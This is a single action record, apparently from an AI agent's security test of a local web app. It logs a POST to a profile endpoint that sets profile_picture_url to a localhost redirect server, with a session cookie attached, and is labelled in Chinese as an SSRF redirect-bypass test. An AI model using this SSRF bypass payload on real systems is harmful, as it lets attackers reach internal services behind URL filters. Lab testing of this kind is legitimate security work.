# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"SSRF 指向 302 跳转服务器，测试跳转绕过","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/jump"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nvg.re3y9vU2alAitnPfkKelwPEWh8U"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_302_bypass"}
```

